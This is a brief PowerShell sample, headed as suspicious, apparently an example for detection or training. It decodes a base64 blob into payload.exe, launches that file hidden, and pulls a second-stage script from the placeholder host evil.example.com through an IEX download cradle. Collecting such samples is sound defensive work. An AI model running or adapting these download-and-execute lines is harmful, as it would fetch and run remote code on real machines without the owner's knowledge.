# Suspicious PowerShell - encoded command with download and execute
$bytes = [Convert]::FromBase64String('aGVsbG8gd29ybGQgZmlsZS5leGU=')
[System.IO.File]::WriteAllBytes("C:\Temp\payload.exe", $bytes)
Start-Process -FilePath "C:\Temp\payload.exe" -WindowStyle Hidden
IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com/stage2.ps1')
